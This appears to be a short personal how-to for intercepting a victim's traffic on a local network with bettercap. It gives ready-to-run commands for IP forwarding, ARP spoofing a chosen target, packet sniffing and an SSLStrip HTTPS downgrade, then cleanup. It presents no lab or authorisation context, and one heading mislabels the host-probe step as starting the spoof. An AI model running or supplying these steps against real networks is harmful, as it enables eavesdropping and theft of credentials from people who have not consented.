#### 1. Enable IP forwarding
```sh
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```
(This automatically goes back to 0 after reboot)

#### 2. Launch
```sh
sudo bettercap -iface <*your_network_interface>
```
*`wlp0s20f3`

#### 3. Start ARP spoofing
```sh
net.probe on
```

#### 4. List hosts
```sh
net.show
```

#### 5. Identify your victim's IP and the Gateway IP
Now start spoofing:
```sh
set arp.spoof.targets <victim_ip>
arp.spoof on
```

#### 6. Optionally sniff:
```sh
set net.sniff.verbose true
net.sniff on
```

#### 7. You can also use: (Not sure if this works)
```sh
set http.proxy.sslstrip true
http.proxy on
```
SSLStrip will try to downgrade HTTPS to HTTP where possible (many modern sites prevent this now via HSTS)

#### 8. Verify the attack

On the victim's machine:
- Try browsing some insecure (HTTP) sites.

On the attacker side:
- Use `tcpdump` or `wireshark` to see if traffic is being intercepted.

#### 9. Cleanup

Once done:
```sh
arp.spoof off
net.sniff off
http.proxy off
```
Also disable IP forwarding:
```
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
```